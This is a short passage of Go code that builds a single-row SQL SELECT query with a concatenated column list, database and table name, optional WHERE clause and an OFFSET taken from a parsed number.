		if n, err := strconv.Atoi(v); err == nil && n > 0 {
			start = n - 1
		}
	}
	return fmt.Sprintf("SELECT %s FROM %s.%s%s LIMIT 1 OFFSET %d", d.concat(cols...), db, table, where, start)
}
